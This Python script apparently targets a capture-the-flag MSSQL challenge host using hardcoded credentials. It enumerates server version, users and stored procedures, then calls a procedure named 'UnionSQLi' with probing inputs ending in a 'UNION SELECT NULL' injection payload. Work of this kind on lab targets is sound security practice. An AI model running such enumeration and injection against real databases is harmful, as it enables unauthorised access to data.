#!/usr/bin/env python3
import sys

HOST = "challenges.ringzer0ctf.com"
PORT = 10360
USER = "worker"
PASSWORD = "NorthSec2023!"
DB = "god"


def connect():
    try:
        import pymssql
        return "pymssql", pymssql.connect(server=HOST, port=PORT, user=USER, password=PASSWORD, database=DB, login_timeout=8, timeout=12)
    except Exception as e:
        print(f"pymssql unavailable/failed: {e}", file=sys.stderr)
    try:
        import pyodbc
        connstr = (
            "DRIVER={ODBC Driver 18 for SQL Server};"
            f"SERVER={HOST},{PORT};DATABASE={DB};UID={USER};PWD={PASSWORD};"
            "TrustServerCertificate=yes;Encrypt=no;Connection Timeout=8"
        )
        return "pyodbc", pyodbc.connect(connstr, timeout=12)
    except Exception as e:
        print(f"pyodbc unavailable/failed: {e}", file=sys.stderr)
    raise SystemExit("no MSSQL driver available")


def run(cur, sql):
    print("\n--- SQL ---")
    print(sql)
    try:
        cur.execute(sql)
        while True:
            if cur.description:
                cols = [c[0] for c in cur.description]
                print("COLUMNS:", cols)
                for row in cur.fetchall():
                    print("ROW:", tuple(row))
            if not cur.nextset():
                break
    except Exception as e:
        print("ERROR:", repr(e))


def main():
    driver, conn = connect()
    print("DRIVER:", driver)
    cur = conn.cursor()
    queries = [
        "SELECT @@version AS version, DB_NAME() AS db, SYSTEM_USER AS system_user, USER_NAME() AS db_user",
        "SELECT name, type_desc FROM sys.objects WHERE name LIKE '%Union%' OR name LIKE '%SQLi%' ORDER BY name",
        "SELECT SPECIFIC_SCHEMA, SPECIFIC_NAME, ROUTINE_TYPE, DATA_TYPE FROM INFORMATION_SCHEMA.ROUTINES WHERE ROUTINE_NAME LIKE '%Union%'",
        "SELECT p.name, p.parameter_id, TYPE_NAME(p.user_type_id) AS typ, p.max_length, p.is_output FROM sys.parameters p JOIN sys.objects o ON p.object_id=o.object_id WHERE o.name='UnionSQLi' ORDER BY p.parameter_id",
        "EXEC [god].[dbo].[UnionSQLi]",
        "EXEC [dbo].[UnionSQLi]",
        "EXEC [god].[dbo].[UnionSQLi] ''",
        "EXEC [god].[dbo].[UnionSQLi] '1'",
        "EXEC [god].[dbo].[UnionSQLi] '1 UNION SELECT NULL'",
    ]
    for q in queries:
        run(cur, q)


if __name__ == "__main__":
    main()
